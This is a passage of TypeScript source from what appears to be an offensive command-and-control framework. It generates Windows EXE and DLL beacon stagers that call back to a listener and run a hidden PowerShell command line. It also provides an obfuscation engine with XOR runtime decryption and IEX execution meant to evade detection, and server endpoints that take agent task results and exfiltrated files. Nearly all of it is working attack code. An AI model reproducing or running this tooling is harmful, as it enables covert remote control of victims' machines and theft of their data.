        });
        break;
      case 'python':
        rawPayload = payloadGenerator.generatePython(options.listenerUrl, {
          format: 'python',
          listenerUrl: options.listenerUrl,
          obfuscationLevel: options.obfuscationLevel,
          sleepInterval: options.timeout,
          jitter: options.jitter,
          evasionTechniques: []
        });
        break;
      case 'hta':
        rawPayload = payloadGenerator.generateHTA(options.listenerUrl, {
          format: 'hta',
          listenerUrl: options.listenerUrl,
          obfuscationLevel: options.obfuscationLevel,
          sleepInterval: options.timeout,
          jitter: options.jitter,
          evasionTechniques: []
        });
        break;
      case 'macro':
        rawPayload = payloadGenerator.generateMacro(options.listenerUrl, {
          format: 'vba',
          listenerUrl: options.listenerUrl,
          obfuscationLevel: options.obfuscationLevel,
          sleepInterval: options.timeout,
          jitter: options.jitter,
          evasionTechniques: []
        });
        break;
      case 'exe':
        rawPayload = this.generateExeStager(options);
        break;
      case 'dll':
        rawPayload = this.generateDllStager(options);
        break;
      default:
        throw new Error(`Unsupported stager format: ${format}`);
    }

    // Apply encoding if specified
    let finalPayload = rawPayload;
    if (options.encoding && options.encoding !== 'none') {
      finalPayload = this.encodePayload(rawPayload, options.encoding);
    }

    const stager: Stager = {
      id,
      name: `stager_${format}_${Date.now()}`,
      listenerId: options.listenerUrl, // Using URL as identifier
      format,
      payload: Buffer.from(finalPayload).toString('base64'),
      options,
      createdAt: new Date(),
      downloads: 0
    };

    this.stagers.set(id, stager);
    return stager;
  }

  /**
   * Generate EXE stager template (source code for compilation)
   */
  private generateExeStager(options: StagerOptions): string {
    const encodedUrl = Buffer.from(options.listenerUrl).toString('base64');
    return `/*
 * C2 Framework Lite - EXE Stager Template
 * Generated: ${new Date().toISOString()}
 * Format: C/C++ source (compile with MinGW or MSVC)
 */

#include <windows.h>
#include <winhttp.h>
#include <stdio.h>
#include <string.h>

#pragma comment(lib, "winhttp.lib")

#define SERVER_URL "${encodedUrl}"
#define SLEEP_INTERVAL ${options.timeout || 5000}
#define JITTER ${options.jitter || 20}

static char session_id[64];
static volatile int running = 1;

DWORD WINAPI BeaconThread(LPVOID lpParam) {
    HINTERNET hSession = NULL, hConnect = NULL, hRequest = NULL;
    BOOL bResults = FALSE;
    DWORD dwSize = 0;
    DWORD dwDownloaded = 0;
    LPSTR pszOutBuffer;
    
    // Initialize WinHTTP
    hSession = WinHttpOpen(L"C2-Agent/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                           WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) goto cleanup;
    
    // Decode server URL
    char decoded_url[256];
    int url_len = 0;
    // Base64 decode SERVER_URL into decoded_url (implementation omitted)
    
    while (running) {
        WCHAR wszUrl[256];
        MultiByteToWideChar(CP_UTF8, 0, decoded_url, -1, wszUrl, 256);
        
        // Connect to server
        hConnect = WinHttpConnect(hSession, wszUrl, INTERNET_DEFAULT_HTTPS_PORT, 0);
        if (!hConnect) { Sleep(30000); continue; }
        
        // Open request
        hRequest = WinHttpOpenRequest(hConnect, L"POST", L"/api/agent/checkin",
                                      NULL, WINHTTP_NO_REFERER,
                                      WINHTTP_DEFAULT_ACCEPT_TYPES, 0);
        if (!hRequest) { WinHttpCloseHandle(hConnect); Sleep(30000); continue; }
        
        // Build JSON payload
        char json_body[1024];
        snprintf(json_body, sizeof(json_body),
                 "{\"session_id\":\"%s\",\"timestamp\":\"%d\"}",
                 session_id, (int)time(NULL));
        
        // Send request
        bResults = WinHttpSendRequest(hRequest,
            L"Content-Type: application/json\r\n",
            -1L, json_body, strlen(json_body),
            strlen(json_body), 0);
        
        if (bResults) {
            bResults = WinHttpReceiveResponse(hRequest, NULL);
            // Process response...
        }
        
        // Cleanup handles
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        
        // Sleep with jitter
        int jitter_range = SLEEP_INTERVAL * JITTER / 100;
        int actual_sleep = SLEEP_INTERVAL + (rand() % (jitter_range * 2)) - jitter_range;
        if (actual_sleep < 1000) actual_sleep = 1000;
        Sleep(actual_sleep);
    }
    
cleanup:
    if (hRequest) WinHttpCloseHandle(hRequest);
    if (hConnect) WinHttpCloseHandle(hConnect);
    if (hSession) WinHttpCloseHandle(hSession);
    return 0;
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    // Generate session ID
    sprintf(session_id, "EXE_%08x%08x", rand(), rand());
    
    // Hide console window (optional)
    // ShowWindow(GetConsoleWindow(), SW_HIDE);
    
    // Start beacon thread
    HANDLE hThread = CreateThread(NULL, 0, BeaconThread, NULL, 0, NULL);
    if (hThread) WaitForSingleObject(hThread, INFINITE);
    
    return 0;
}`;
  }

  /**
   * Generate DLL stager template
   */
  private generateDllStager(options: StagerOptions): string {
    const encodedUrl = Buffer.from(options.listenerUrl).toString('base64');
    return `/*
 * C2 Framework Lite - DLL Stager Template
 * Generated: ${new Date().toISOString()}
 * Format: C/C++ DLL source (exported function: DllMain)
 */

#include <windows.h>
#include <process.h>

#define SERVER_URL "${encodedUrl}"
#define SLEEP_INTERVAL ${options.timeout || 5000}

static volatile DWORD g_beacon_thread_id = 0;

DWORD WINAPI BeaconWorker(LPVOID lpParam) {
    // Beacon implementation similar to EXE stager
    while (TRUE) {
        // Check-in logic here
        Sleep(SLEEP_INTERVAL);
    }
    return 0;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call) {
        case DLL_PROCESS_ATTACH:
            DisableThreadLibraryCalls(hModule);
            // Start beacon in background thread
            CloseHandle(CreateThread(NULL, 0, BeaconWorker, NULL, 0, &g_beacon_thread_id));
            break;
        case DLL_PROCESS_DETACH:
            // Cleanup
            break;
    }
    return TRUE;
}

// Export for rundll32 execution
extern "C" __declspec(dllexport) void CALLBACK EntryPoint(HWND hWnd, HINSTANCE hInst, LPSTR lpszCmdLine, int nCmdShow) {
    BeaconWorker(NULL);
}`;
  }

  /**
   * Encode payload using specified method
   */
  private encodePayload(payload: string, encoding: string): string {
    switch (encoding) {
      case 'base64':
        return Buffer.from(payload).toString('base64');
      case 'hex':
        return Buffer.from(payload).toString('hex');
      case 'url':
        return encodeURIComponent(payload);
      default:
        return payload;
    }
  }

  /**
   * Get stager by ID
   */
  getStager(id: string): Stager | undefined {
    return this.stagers.get(id);
  }

  /**
   * Get all stagers
   */
  getStagers(): Stager[] {
    return Array.from(this.stagers.values())
      .sort((a, b) => b.createdAt.getTime() - a.createdAt.getTime());
  }

  /**
   * Increment download count
   */
  recordDownload(id: string): boolean {
    const stager = this.stagers.get(id);
    if (!stager) return false;
    stager.downloads++;
    stager.lastDownloaded = new Date();
    return true;
  }

  /**
   * Delete stager
   */
  deleteStager(id: string): boolean {
    return this.stagers.delete(id);
  }

  /**
   * Get stagers by format
   */
  getStagersByFormat(format: string): Stager[] {
    return this.getStagers().filter(s => s.format === format);
  }

  /**
   * Get total count
   */
  getCount(): number {
    return this.stagers.size;
  }
}

const stagerManager = new StagerManager();

// ============================================================================
// OBFUSCATION ENGINE CLASS
// ============================================================================

/**
 * Obfuscation result interface
 */
interface ObfuscationResult {
  original: string;
  obfuscated: string;
  technique: string;
  stats: {
    originalLength: number;
    obfuscatedLength: number;
    compressionRatio: number;
    entropy: number;
  };
}

/**
 * Comprehensive payload obfuscation engine
 * Supports multiple encoding techniques and chains
 */
class ObfuscationEngine {
  /**
   * Obfuscate PowerShell script
   */
  obfuscatePowerShell(script: string, level: number = 1): ObfuscationResult {
    let obfuscated = script;
    
    // Level 1: Basic variable renaming
    if (level >= 1) {
      obfuscated = this.psVariableRename(obfuscated);
    }
    
    // Level 2: String encoding
    if (level >= 2) {
      obfuscated = this.psStringEncoding(obfuscated);
    }
    
    // Level 3: Whitespace manipulation & comment removal
    if (level >= 3) {
      obfuscated = this.psWhitespaceManipulation(obfuscated);
    }
    
    // Level 4: Advanced encoding with runtime decryption
    if (level >= 4) {
      obfuscated = this.psAdvancedEncoding(obfuscated);
    }
    
    return {
      original: script,
      obfuscated,
      technique: `powershell_level_${level}`,
      stats: this.calculateStats(script, obfuscated)
    };
  }

  /**
   * PowerShell variable renaming
   */
  private psVariableRename(code: string): string {
    let result = code;
    
    // Common PowerShell variable mappings
    const varMappings: [string, string][] = [
      ['\$Script:', '\$SC:'],
      ['\$env:', '\$e:'],
      ['\$ErrorActionPreference', '\$EAP'],
      ['\$true', '\$tRue'],
      ['\$false', '\$faLse'],
      ['\$null', '\$nuLL'],
      ['\$PSScriptRoot', '\$PSRoot'],
      ['\$MyInvocation', '\$MyInv'],
      ['\$PID', '\$pID']
    ];
    
    for (const [from, to] of varMappings) {
      result = result.replace(new RegExp(from, 'g'), to);
    }
    
    return result;
  }

  /**
   * PowerShell string encoding
   */
  private psStringEncoding(code: string): string {
    // Encode string literals (simple heuristic)
    return code.replace(
      /"([^"]{8,})"/g,
      (match, content) => {
        // Don't encode strings with variables or special chars
        if (content.includes('$') || content.includes('{') || content.includes('(')) {
          return match;
        }
        const encoded = Buffer.from(content).toString('base64');
        return `([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("${encoded}")))`;
      }
    );
  }

  /**
   * PowerShell whitespace manipulation
   */
  private psWhitespaceManipulation(code: string): string {
    let result = code;
    
    // Remove single-line comments (but keep #region etc)
    result = result.replace(/^#(?!region|endregion|.*<|#).*$/gm, '');
    
    // Remove multi-line comments
    result = result.replace(/<#[\s\S]*?#>/g, '');
    
    // Compress multiple blank lines
    result = result.replace(/\n\s*\n\s*\n/g, '\n\n');
    
    // Compress spaces within lines (careful with strings)
    // This is simplified - real implementation needs AST parsing
    
    return result.trim();
  }

  /**
   * Advanced PowerShell encoding with runtime decryption
   */
  private psAdvancedEncoding(code: string): string {
    // XOR encode the entire script
    const key = this.generateRandomKey(16);
    const xored = this.xorEncode(code, key);
    const base64Encoded = Buffer.from(xored).toString('base64');
    
    return `
# Obfuscated Payload - Level 4
$ErrorActionPreference = "SilentlyContinue"

# Decryption key (split for evasion)
$k1="${key.substring(0, 8)}"
$k2="${key.substring(8)}"
$key=$k1+$k2

# Encrypted payload
$payload="${base64Encoded}"

# Decryption function
function Decrypt-Data($data, $k) {
    $bytes = [Convert]::FromBase64String($data)
    $keyBytes = [System.Text.Encoding]::UTF8.GetBytes($k)
    $result = @()
    for ($i = 0; $i -lt $bytes.Length; $i++) {
        $result += $bytes[$i] -bxor $keyBytes[$i % $keyBytes.Length]
    }
    return [System.Text.Encoding]::UTF8.GetString($result)
}

# Execute decrypted payload
IEX (Decrypt-Data $payload $key)`;
  }

  /**
   * Encode CMD command
   */
  obfuscateCMD(command: string): ObfuscationResult {
    const techniques = [
      {
        name: 'cmd_char_insertion',
        result: this.cmdCharInsertion(command)
      },
      {
        name: 'cmd_env_var_split',
        result: this.cmdEnvVarSplit(command)
      },
      {
        name: 'cmd_base64',
        result: this.cmdBase64Encode(command)
      }
    ];
    
    // Use the most effective technique (by size increase)
    const best = techniques.sort((a, b) => b.result.stats.compressionRatio - a.result.stats.compressionRatio)[0];
    
    return {
      original: command,
      obfuscated: best.result.obfuscated,
      technique: best.name,
      stats: best.result.stats
    };
  }

  /**
   * CMD character insertion (caret escaping)
   */
  private cmdCharInsertion(cmd: string): string {
    // Insert carets before special characters
    return cmd.replace(/[&|<>^]/g, '^$&');
  }

  /**
   * CMD environment variable splitting
   */
  private cmdEnvVarSplit(cmd: string): string {
    // Split command using environment variable concatenation
    const parts: string[] = [];
    for (let i = 0; i < cmd.length; i += 3) {
      parts.push(`"${cmd.substring(i, i + 3)}"`);
    }
    return parts.join('%');
  }

  /**
   * CMD Base64 encoding (for powershell -enc style)
   */
  private cmdBase64Encode(cmd: string): string {
    // Convert to UTF-16LE then base64 (PowerShell -enc format)
    const utf16le = Buffer.from(cmd, 'utf16le');
    const base64 = utf16le.toString('base64');
    return `powershell -NoP -NonI -W Hidden -Enc ${base64}`;
  }

  /**
   * Multiple Base64 variations
   */
  obfuscateBase64(input: string, variation: number = 0): ObfuscationResult {
    const variations = [
      {
        name: 'standard_base64',
        transform: (s: string) => Buffer.from(s).toString('base64'),
        decode: '[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String("{payload}"))'
      },
      {
        name: 'url_safe_base64',
        transform: (s: string) => Buffer.from(s).toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=/g, ''),
        decode: '[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String("{payload}".Replace("-","+").Replace("_","/") + "=="))'
      },
      {
        name: 'reversed_base64',
        transform: (s: string) => Buffer.from(s.split('').reverse().join('')).toString('base64'),
        decode: '[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String("{payload}"))[-1..-1] | %{$_=-join $_[-1..-1]}'
      },
      {
        name: 'chunked_base64',
        transform: (s: string) => {
          const b64 = Buffer.from(s).toString('base64');
          const chunks = b64.match(/.{1,50}/g) || [];
          return chunks.join('\" + \"');
        },
        decode: '"{payload}"'
      },
      {
        name: 'nested_base64',
        transform: (s: string) => {
          const firstPass = Buffer.from(s).toString('base64');
          return Buffer.from(firstPass).toString('base64');
        },
        decode: '[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String([System.Convert]::FromBase64String("{payload}")))'
      }
    ];
    
    const v = variations[variation % variations.length];
    const obfuscated = v.transform(input);
    
    return {
      original: input,
      obfuscated,
      technique: v.name,
      decodeCommand: v.decode.replace('{payload}', obfuscated),
      stats: this.calculateStats(input, obfuscated)
    };
  }

  /**
   * XOR encoding with key
   */
  obfuscateXOR(input: string, key?: string): ObfuscationResult {
    const xorKey = key || this.generateRandomKey(8);
    const xored = this.xorEncode(input, xorKey);
    const hexEncoded = Buffer.from(xored).toString('hex');
    const base64Encoded = Buffer.from(xored).toString('base64');
    
    return {
      original: input,
      obfuscated: xored,
      technique: 'xor_encoding',
      key: xorKey,
      outputs: {
        raw_hex: hexEncoded,
        base64: base64Encoded,
        key: xorKey,
        key_hex: Buffer.from(xorKey).toString('hex')
      },
      stats: this.calculateStats(input, base64Encoded),
      decoderCode: this.generateXORDecoder(xorKey, base64Encoded)
    };
  }

  /**
   * Custom encoding chain
   */
  obfuscateCustom(input: string, chain: string[]): ObfuscationResult {
    let current = input;
    const appliedTechniques: string[] = [];
    
    for (const step of chain) {
      switch (step.toLowerCase()) {
        case 'base64':
          current = Buffer.from(current).toString('base64');
          appliedTechniques.push('base64');
          break;
        case 'reverse':
          current = current.split('').reverse().join('');
          appliedTechniques.push('reverse');
          break;
        case 'xor':
          current = this.xorEncode(current, this.generateRandomKey(4));
          appliedTechniques.push('xor');
          break;
        case 'url_encode':
          current = encodeURIComponent(current);
          appliedTechniques.push('url_encode');
          break;
        case 'hex':
          current = Buffer.from(current).toString('hex');
          appliedTechniques.push('hex');
          break;
        case 'rot13':
          current = this.rot13(current);
          appliedTechniques.push('rot13');
          break;
        case 'double_base64':
          current = Buffer.from(Buffer.from(current).toString('base64')).toString('base64');
          appliedTechniques.push('double_base64');
          break;
        default:
          // Skip unknown transformations
          break;
      }
    }
    
    return {
      original: input,
      obfuscated: current,
      technique: 'custom_chain',
      chain: appliedTechniques,
      stats: this.calculateStats(input, current),
      decoderCode: this.generateChainDecoder(chain, appliedTechniques)
    };
  }

  /**
   * XOR encode helper
   */
  private xorEncode(input: string, key: string): string {
    const inputBytes = Buffer.from(input, 'utf8');
    const keyBytes = Buffer.from(key, 'utf8');
    const output = Buffer.alloc(inputBytes.length);
    
    for (let i = 0; i < inputBytes.length; i++) {
      output[i] = inputBytes[i] ^ keyBytes[i % keyBytes.length];
    }
    
    return output.toString('binary');
  }

  /**
   * ROT13 transformation
   */
  private rot13(input: string): string {
    return input.replace(/[a-zA-Z]/g, (c) => {
      const base = c <= 'Z' ? 65 : 97;
      return String.fromCharCode(((c.charCodeAt(0) - base + 13) % 26) + base);
    });
  }

  /**
   * Generate random key
   */
  private generateRandomKey(length: number): string {
    return randomBytes(length).toString('hex').substring(0, length);
  }

  /**
   * Calculate statistics about obfuscation
   */
  private calculateStats(original: string, obfuscated: string): ObfuscationResult['stats'] {
    const entropy = this.calculateEntropy(obfuscated);
    return {
      originalLength: original.length,
      obfuscatedLength: obfuscated.length,
      compressionRatio: obfuscated.length / Math.max(original.length, 1),
      entropy
    };
  }

  /**
   * Calculate Shannon entropy of string
   */
  private calculateEntropy(str: string): number {
    const freq: Record<string, number> = {};
    for (const char of str) {
      freq[char] = (freq[char] || 0) + 1;
    }
    
    let entropy = 0;
    const len = str.length;
    for (const count of Object.values(freq)) {
      const p = count / len;
      if (p > 0) {
        entropy -= p * Math.log2(p);
      }
    }
    
    return entropy;
  }

  /**
   * Generate XOR decoder code snippet
   */
  private generateXORDecoder(key: string, payload: string): string {
    return `
# XOR Decoder
$key = "${key}"
$payload = "${payload}"
$bytes = [Convert]::FromBase64String($payload)
$keyBytes = [Text.Encoding]::UTF8.GetBytes($key)
$result = @()
for ($i = 0; $i -lt $bytes.Length; $i++) {
    $result += $bytes[$i] -bxor $keyBytes[$i % $keyBytes.Length]
}
[Text.Encoding]::UTF8.GetString($result) | Invoke-Expression`;
  }

  /**
   * Generate chain decoder code
   */
  private generateChainDecoder(originalChain: string[], appliedChain: string[]): string {
    const reverseSteps: string[] = [];
    
    // Build reverse chain
    for (let i = appliedChain.length - 1; i >= 0; i--) {
      const step = appliedChain[i];
      switch (step) {
        case 'base64':
          reverseSteps.push('[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($_input))');
          break;
        case 'reverse':
          reverseSteps.push('(-join $_input[-1..-1])');
          break;
        case 'hex':
          reverseSteps.push('[Text.Encoding]::UTF8.GetString(($_input -split "(?<=\G)(?=.{2})" -ne "" | ForEach-Object { [char][Convert]::ToInt16($_, 16) }) -join "")');
          break;
        case 'url_encode':
          reverseSteps.push('[URI]::UnescapeDataString($_input)');
          break;
        case 'rot13':
          reverseSteps.push('$_input.ToCharArray() | ForEach-Object { $c = [int]$_; if ($c -ge 65 -and $c -le 90) { $c = (($c - 65 + 13) % 26) + 65 }; if ($c -ge 97 -and $c -le 122) { $c = (($c - 97 + 13) % 26) + 97 }; [char]$c } -join ""');
          break;
        default:
          reverseSteps.push('$_input');
      }
    }
    
    return `# Chain Decoder (${originalChain.join(' -> ')})
$input = "$PAYLOAD_PLACEHOLDER"
${reverseSteps.map((step, i) => `$_step${i + 1} = ${step}`).join(';\n')}
$decoded = $_step${reverseSteps.length}
$decoded | Invoke-Expression`;
  }

  /**
   * Get available obfuscation techniques
   */
  getAvailableTechniques(): { name: string; description: string; category: string }[] {
    return [
      { name: 'powershell_obfuscation', description: 'PowerShell-specific obfuscation (variable rename, string encoding, etc.)', category: 'Language Specific' },
      { name: 'cmd_encoding', description: 'CMD/Batch command encoding techniques', category: 'Language Specific' },
      { name: 'base64_standard', description: 'Standard Base64 encoding', category: 'Encoding' },
      { name: 'base64_urlsafe', description: 'URL-safe Base64 encoding', category: 'Encoding' },
      { name: 'base64_nested', description: 'Nested/double Base64 encoding', category: 'Encoding' },
      { name: 'base64_chunked', description: 'Chunked Base64 encoding', category: 'Encoding' },
      { name: 'xor_encoding', description: 'XOR cipher encoding with custom key', category: 'Encryption' },
      { name: 'rot13', description: 'ROT13 letter rotation', category: 'Encoding' },
      { name: 'reverse', description: 'String reversal', category: 'Transformation' },
      { name: 'url_encode', description: 'URL encoding', category: 'Encoding' },
      { name: 'hex_encoding', description: 'Hexadecimal encoding', category: 'Encoding' },
      { name: 'custom_chain', description: 'Custom multi-step encoding chain', category: 'Advanced' }
    ];
  }
}

const obfuscationEngine = new ObfuscationEngine();

// ============================================================================
// ACTIVITY LOGGER CLASS
// ============================================================================

/**
 * Activity log entry
 */
interface ActivityLogEntry {
  id: string;
  timestamp: Date;
  type: 'info' | 'warning' | 'error' | 'success' | 'task' | 'agent' | 'listener' | 'module';
  category: string;
  message: string;
  details?: Record<string, unknown>;
  userId?: string;
}

/**
 * Activity logger for audit trail and dashboard display
 */
class ActivityLogger {
  private logs: ActivityLogEntry[] = [];
  private maxLogs: number = 1000;

  /**
   * Log an activity event
   */
  log(type: ActivityLogEntry['type'], category: string, message: string, details?: Record<string, unknown>): void {
    const entry: ActivityLogEntry = {
      id: generateId('log'),
      timestamp: new Date(),
      type,
      category,
      message,
      details
    };

    this.logs.unshift(entry);

    // Trim old logs if exceeding max
    if (this.logs.length > this.maxLogs) {
      this.logs = this.logs.slice(0, this.maxLogs);
    }
  }

  /**
   * Get recent activity logs
   */
  getRecent(limit: number = 50): ActivityLogEntry[] {
    return this.logs.slice(0, limit);
  }

  /**
   * Get logs by type
   */
  getByType(type: ActivityLogEntry['type']): ActivityLogEntry[] {
    return this.logs.filter(l => l.type === type);
  }

  /**
   * Get logs by time range
   */
  getByTimeRange(start: Date, end: Date): ActivityLogEntry[] {
    return this.logs.filter(l => l.timestamp >= start && l.timestamp <= end);
  }

  /**
   * Get activity counts by type for dashboard graphs
   */
  getActivityCounts(hours: number = 24): Record<string, number> {
    const cutoff = new Date(Date.now() - hours * 60 * 60 * 1000);
    const counts: Record<string, number> = {};

    for (const log of this.logs) {
      if (log.timestamp >= cutoff) {
        counts[log.type] = (counts[log.type] || 0) + 1;
      }
    }

    return counts;
  }

  /**
   * Get hourly activity distribution for graphing
   */
  getHourlyDistribution(hours: number = 24): { hour: string; count: number }[] {
    const now = new Date();
    const distribution: { hour: string; count: number }[] = [];

    for (let i = hours - 1; i >= 0; i--) {
      const hourStart = new Date(now.getTime() - i * 60 * 60 * 1000);
      hourStart.setMinutes(0, 0, 0);
      const hourEnd = new Date(hourStart.getTime() + 60 * 60 * 1000);

      const count = this.logs.filter(l => l.timestamp >= hourStart && l.timestamp < hourEnd).length;
      distribution.push({
        hour: hourStart.toLocaleTimeString('en-US', { hour: '2-digit', minute: '2-digit' }),
        count
      });
    }

    return distribution;
  }

  /**
   * Clear all logs
   */
  clear(): void {
    this.logs = [];
  }

  /**
   * Get total count
   */
  getCount(): number {
    return this.logs.length;
  }
}

const activityLogger = new ActivityLogger();

// ============================================================================
// INITIALIZE MANAGERS
// ============================================================================

const agentManager = new AgentManager();
const listenerManager = new ListenerManager();
const payloadGenerator = new PayloadGenerator();
const moduleExecutor = new ModuleExecutor();
const downloadManager = new DownloadManager();

// Track server start time for uptime calculation
const serverStartTime = new Date();

// ============================================================================
// DEMO MODE - SIMULATED AGENTS
// ============================================================================

/**
 * Initialize demo mode with simulated agents
 */
function initializeDemoMode(): void {
  if (!DEMO_MODE.enabled) return;

  console.log('\n[*] Initializing Demo Mode...');
  console.log(`[*] Creating ${DEMO_MODE.simulatedAgents} simulated agents...\n`);

  // Create demo listener
  const demoListener = listenerManager.createListener({
    name: 'Demo HTTP Listener',
    type: 'http',
    description: 'Default listener for demo mode',
    port: 8080,
    beaconInterval: 30,
    jitter: 20
  });
  listenerManager.startListener(demoListener.id);

  // Create simulated agents
  const demoAgents = [
    {
      hostname: 'WORKSTATION-WIN01',
      username: 'CORP\\Administrator',
      domain: 'CORP.LOCAL',
      internalIp: '192.168.1.100',
      externalIp: '203.0.113.50',
      processName: 'svchost.exe',
      processId: 4521,
      os: 'Windows',
      osVersion: 'Windows 10 Pro (Build 19045)',
      osArch: 'x64',
      integrityLevel: 'high' as const,
      isAdmin: true,
      isElevated: true
    },
    {
      hostname: 'WORKSTATION-WIN02',
      username: 'CORP\\jsmith',
      domain: 'CORP.LOCAL',
      internalIp: '192.168.1.101',
      externalIp: '203.0.113.51',
      processName: 'chrome.exe',
      processId: 5821,
      os: 'Windows',
      osVersion: 'Windows 11 Pro (Build 22631)',
      osArch: 'x64',
      integrityLevel: 'medium' as const,
      isAdmin: false,
      isElevated: false
    },
    {
      hostname: 'SRV-FILESERVER01',
      username: 'CORP\\svc_backup',
      domain: 'CORP.LOCAL',
      internalIp: '192.168.1.200',
      externalIp: '203.0.113.60',
      processName: 'notepad++.exe',
      processId: 8932,
      os: 'Windows',
      osVersion: 'Windows Server 2019 (Build 17763)',
      osArch: 'x64',
      integrityLevel: 'system' as const,
      isAdmin: true,
      isElevated: true
    },
    {
      hostname: 'srv-linux-web01',
      username: 'www-data',
      domain: 'localdomain',
      internalIp: '192.168.1.150',
      externalIp: '203.0.113.70',
      processName: 'apache2',
      processId: 1234,
      os: 'Linux',
      osVersion: 'Ubuntu 22.04 LTS',
      osArch: 'x86_64',
      integrityLevel: 'low' as const,
      isAdmin: false,
      isElevated: false
    },
    {
      hostname: 'MacBook-Pro-MBP',
      username: 'developer',
      domain: 'local',
      internalIp: '192.168.1.175',
      externalIp: '203.0.113.80',
      processName: 'Terminal',
      processId: 5678,
      os: 'macOS',
      osVersion: 'macOS Sonoma 14.2',
      osArch: 'arm64',
      integrityLevel: 'medium' as const,
      isAdmin: false,
      isElevated: false
    }
  ];

  // Stagger first seen times to look realistic
  const baseTime = new Date();
  baseTime.setMinutes(baseTime.getMinutes() - 60); // 1 hour ago

  demoAgents.forEach((agentData, index) => {
    const sessionId = generateSessionId();
    const firstSeen = new Date(baseTime.getTime() + index * 600000); // 10 min apart
    const lastCheckin = new Date(firstSeen.getTime() + Math.random() * 300000);

    const agent = agentManager.createAgent(sessionId, {
      ...agentData,
      firstSeen,
      lastCheckin,
      sleepInterval: 5000 + Math.random() * 25000,
      jitter: 10 + Math.floor(Math.random() * 30)
    }, demoListener.id);

    listenerManager.registerAgentConnection(demoListener.id, agent.id);

    console.log(`  [+] Created agent: ${agent.hostname} (${agent.sessionId})`);
  });

  console.log(`\n[*] Demo mode initialized with ${demoAgents.length} agents\n`);
  console.log('[*] Use GET /dashboard to view dashboard statistics');
  console.log('[*] Use GET /agents to list all agents');
  console.log('[*] Use GET /modules to list available modules\n');
}

// ============================================================================
// API ROUTES - AGENT ENDPOINTS
// ============================================================================

/**
 * Agent check-in endpoint
 * Agents call this to establish/maintain connection
 */
app.post('/api/agent/checkin', async (c) => {
  try {
    const body = await c.req.json();
    const { session_id, agent_info, listener_id } = body;

    // Validate required fields
    if (!session_id) {
      return c.json(createResponse(false, null, 'Missing session_id'));
    }

    // Check if existing agent
    let agent = agentManager.getAgentBySession(session_id);

    if (agent) {
      // Existing agent - update check-in time and info
      agentManager.updateAgentInfo(agent.id, {
        ...(agent_info || {}),
        lastCheckin: new Date()
      });
    } else {
      // New agent registration
      const listenerId = listener_id || listenerManager.getActiveListeners()[0]?.id;
      if (!listenerId) {
        return c.json(createResponse(false, null, 'No active listeners available'));
      }

      agent = agentManager.createAgent(session_id, agent_info || {}, listenerId);
      listenerManager.registerAgentConnection(listenerId, agent.id);
    }

    // Get pending tasks for this agent
    const pendingTasks = agentManager.getPendingTasks(agent!.id);

    // Mark tasks as sent
    pendingTasks.forEach(task => agentManager.markTaskSent(task.id));

    // Return response with tasks
    return c.json(createResponse(true, {
      session_id: session_id,
      agent_id: agent!.id,
      tasks: pendingTasks.map(t => ({
        id: t.id,
        command: t.command,
        module: t.moduleName,
        params: t.params
      })),
      server_time: new Date().toISOString(),
      actions: pendingTasks.length > 0 ? 'execute_tasks' : 'sleep'
    }));
  } catch (error) {
    return c.json(createResponse(false, null, 'Invalid request body'));
  }
});

/**
 * Agent task result submission
 */
app.post('/api/agent/task/result', async (c) => {
  try {
    const body = await c.req.json();
    const { task_id, agent_id, output, error, exit_code, is_download, download_data, download_name } = body;

    if (!task_id || !agent_id) {
      return c.json(createResponse(false, null, 'Missing task_id or agent_id'));
    }

    const result: Result = {
      taskId: task_id,
      agentId: agent_id,
      output: output || '',
      error: error || '',
      stdout: output || '',
      stderr: error || '',
      exitCode: exit_code || 0,
      completedAt: new Date(),
      isDownload: is_download || false,
      downloadData: download_data,
      downloadName: download_name,
      executionTime: 0
    };

    agentManager.addResult(result);

    // Register download if applicable
    if (result.isDownload && download_data) {
      downloadManager.registerDownload({
        agentId: agent_id,
        filename: download_name || 'unnamed_file',
        path: `/downloads/${download_name || 'unnamed_file'}`,
        size: Buffer.from(download_data, 'base64').length,
        checksum: sha256(download_data)
      });
    }

    return c.json(createResponse(true, { result_id: result.taskId, status: 'received' }));
  } catch (error) {
    return c.json(createResponse(false, null, 'Invalid request body'));
  }
});

/**
 * File download endpoint for agents
 */
app.post('/api/agent/download', async (c) => {
  try {
    const body = await c.req.json();
    const { agent_id, file_path, chunk_index, total_chunks, data } = body;

    // In production, handle chunked file uploads
    // For now, acknowledge receipt

    return c.json(createResponse(true, {
      chunk_received: chunk_index,
      status: 'uploading',
      next_chunk: chunk_index + 1 < total_chunks ? chunk_index + 1 : -1
    }));
  } catch (error) {
    return c.json(createResponse(false, null, 'Invalid request body'));
  }
});

// ============================================================================
// API ROUTES - MANAGEMENT ENDPOINTS
// ============================================================================

/**
 * Health check endpoint
 */
app.get('/api/health', (c) => {
  return c.json(createResponse(true, {
    status: 'healthy',
    version: VERSION,
    framework: FRAMEWORK_NAME,
    uptime: Date.now() - serverStartTime.getTime(),
    demo_mode: DEMO_MODE.enabled,
    timestamp: new Date().toISOString()
  }));
});

/**
 * Dashboard statistics endpoint
 */
app.get('/api/dashboard', (c) => {
  const agentCounts = agentManager.getAgentCount();
  const listeners = listenerManager.getListeners();
  const activeListeners = listeners.filter(l => l.running);

  // Calculate task statistics
  let totalTasks = 0;
  let pendingTasks = 0;
  let completedTasks = 0;
  let failedTasks = 0;

  for (const agent of agentManager.getAllAgents()) {
    for (const task of agent.tasks) {
      totalTasks++;
      switch (task.status) {
        case 'pending': pendingTasks++; break;
        case 'completed': completedTasks++; break;
        case 'error': failedTasks++; break;
      }
    }
  }

  const stats: DashboardStats = {
    totalListeners: listeners.length,
    activeListeners: activeListeners.length,
    totalAgents: agentCounts.total,
    activeAgents: agentCounts.active,
    totalTasks,
